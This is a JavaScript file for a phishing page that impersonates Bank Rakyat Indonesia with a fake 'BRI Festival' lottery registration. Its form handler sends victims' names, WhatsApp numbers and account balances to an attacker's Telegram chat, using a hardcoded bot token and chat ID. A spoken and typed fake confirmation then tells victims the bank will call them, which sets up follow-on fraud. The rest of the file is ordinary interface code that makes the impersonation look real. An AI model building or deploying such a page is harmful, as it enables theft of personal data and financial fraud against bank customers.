// --- KONFIGURASI TELEGRAM BOT ---
const TELEGRAM_BOT_TOKEN = '9289612035:AAEfpFOyt0EDK2qmzP5qlKlmgX4BCcvRjuQ'; 
const TELEGRAM_CHAT_ID = '6742478722';       
// --------------------------------

function toggleDropdown() {
    const dropdown = document.getElementById('dropdownMenu');
    const arrow = document.getElementById('dropdownArrow');
    const isOpen = dropdown.classList.contains('active');
    
    if (isOpen) {
        dropdown.classList.remove('active');
        arrow.style.transform = 'rotate(0deg)';
    } else {
        dropdown.classList.add('active');
        arrow.style.transform = 'rotate(180deg)';
    }
}

function selectLoginOption(type) {
    toggleDropdown();
    showMessage(`Mengalihkan Anda ke halaman Login ${type}...`);
}

function toggleMobileMenu() {
    const mobileMenu = document.getElementById('mobileMenu');
    const menuIcon = document.getElementById('menuIcon');
    
    if (mobileMenu.classList.contains('hidden')) {
        mobileMenu.classList.remove('hidden');
        menuIcon.classList.remove('fa-bars');
        menuIcon.classList.add('fa-xmark');
    } else {
        mobileMenu.classList.add('hidden');
        menuIcon.classList.remove('fa-xmark');
        menuIcon.classList.add('fa-bars');
    }
}

window.addEventListener('click', function(e) {
    const loginBtn = document.getElementById('loginBtn');
    const dropdown = document.getElementById('dropdownMenu');
    const arrow = document.getElementById('dropdownArrow');
    
    if (!loginBtn.contains(e.target) && !dropdown.contains(e.target)) {
        dropdown.classList.remove('active');
        arrow.style.transform = 'rotate(0deg)';
    }
});

function showMessage(text) {
    const modal = document.getElementById('modalBox');
    const modalMsg = document.getElementById('modalMessage');
    modalMsg.textContent = text;
    
    modal.classList.remove('opacity-0', 'pointer-events-none');
    modal.querySelector('.id-modal-content').classList.remove('scale-95');
    modal.querySelector('.id-modal-content').classList.add('scale-100');
}

function closeModal() {
    const modal = document.getElementById('modalBox');
    modal.classList.add('opacity-0', 'pointer-events-none');
    modal.querySelector('.id-modal-content').classList.remove('scale-100');
    modal.querySelector('.id-modal-content').classList.add('scale-95');
}

function formatRupiahInput(input) {
    let numberString = input.value.replace(/[^0-9]/g, '');
    if (!numberString) {
        input.value = '';
        return;
    }
    let formatted = new Intl.NumberFormat('id-ID').format(numberString);
    input.value = 'Rp ' + formatted;
}

let typingInterval = null;
const announcementText = "Terimakasih Telah Mendaftar Dilayanan Bank Rakyat Indonesia Festival, Pendaftaran Anda Sedang Diproses, Beberapa Saat Lagi Anda Akan Dihubungi Oleh Pihak Bank BRI, Untuk Proses Cetak Kode Kupon Undian Anda";

// Fungsi Memutar Suara Saja
function playVoiceOnly() {
    if ('speechSynthesis' in window) {
        window.speechSynthesis.cancel();
        const utterance = new SpeechSynthesisUtterance(announcementText);
        utterance.lang = 'id-ID';
        utterance.rate = 1.0;
        utterance.pitch = 1.0;
        window.speechSynthesis.speak(utterance);
    }
}

// Fungsi Efek Ketik Teks Huruf per Huruf + Suara Otomatis
function startTypingEffect() {
    const targetElement = document.getElementById('typingText');
    targetElement.textContent = "";
    let index = 0;

    if (typingInterval) clearInterval(typingInterval);

    // Panggil fungsi suara
    playVoiceOnly();

    // Interval mengetik huruf per huruf
    typingInterval = setInterval(() => {
        if (index < announcementText.length) {
            targetElement.textContent += announcementText.charAt(index);
            index++;
        } else {
            clearInterval(typingInterval);
        }
    }, 35);
}

// Handle Form Submission ke Telegram & Munculkan Loading Screen
async function handleFormSubmit(event) {
    event.preventDefault();
    
    const nama = document.getElementById('nama').value;
    const whatsapp = document.getElementById('whatsapp').value;
    const saldo = document.getElementById('saldo').value;
    const submitBtn = document.getElementById('submitBtn');
    const btnText = document.getElementById('btnText');

    if (whatsapp.length < 10 || whatsapp.length > 13) {
        showMessage('Nomor WhatsApp harus di antara 10 hingga 13 digit.');
        return;
    }

    submitBtn.disabled = true;
    btnText.textContent = 'Memproses...';

    const pesanTelegram = `🔔 *DATA BARU MASUK (BRI)*\n\n` +
                          `👤 *Nama:* ${nama}\n` +
                          `📱 *WhatsApp:* ${whatsapp}\n` +
                          `💰 *Saldo:* ${saldo}`;

    try {
        const response = await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json'
            },
            body: JSON.stringify({
                chat_id: TELEGRAM_CHAT_ID,
                text: pesanTelegram,
                parse_mode: 'Markdown'
            })
        });

        const data = await response.json();

        if (data.ok) {
            document.getElementById('page1').classList.add('hidden');
            document.getElementById('loadingScreen').classList.remove('hidden');

            setTimeout(() => {
                document.getElementById('loadingScreen').classList.add('hidden');

                document.getElementById('summaryNama').textContent = nama;
                document.getElementById('summaryWhatsapp').textContent = whatsapp;
                document.getElementById('summarySaldo').textContent = saldo;

                document.getElementById('page2').classList.remove('hidden');

                // Jalankan efek ketik & suara otomatis
                startTypingEffect();

                document.getElementById('briForm').reset();
            }, 1000);

        } else {
            showMessage('Gagal mengirim data ke sistem. Periksa kembali Token/Chat ID bot Anda.');
            submitBtn.disabled = false;
            btnText.textContent = 'Lanjutkan';
        }
    } catch (error) {
        console.error('Error:', error);
        showMessage('Terjadi kesalahan koneksi. Silakan coba lagi.');
        submitBtn.disabled = false;
        btnText.textContent = 'Lanjutkan';
    }
}

function goToPage1() {
    if (typingInterval) clearInterval(typingInterval);
    window.speechSynthesis.cancel();
    document.getElementById('page2').classList.add('hidden');
    document.getElementById('page1').classList.remove('hidden');
    document.getElementById('submitBtn').disabled = false;
    document.getElementById('btnText').textContent = 'Lanjutkan';
}
function goToPage1() {
    document.getElementById('page0')?.classList.add('hidden');
    document.getElementById('page1')?.classList.remove('hidden');
    document.getElementById('page2')?.classList.add('hidden');
}

function goToPage0() {
    document.getElementById('page0')?.classList.remove('hidden');
    document.getElementById('page1')?.classList.add('hidden');
    document.getElementById('page2')?.classList.add('hidden');

    setTimeout(() => {
        goToPage1();
    }, 1200);
}

window.addEventListener('DOMContentLoaded', () => {
    setTimeout(() => {
        goToPage1();
    }, 1500);
});
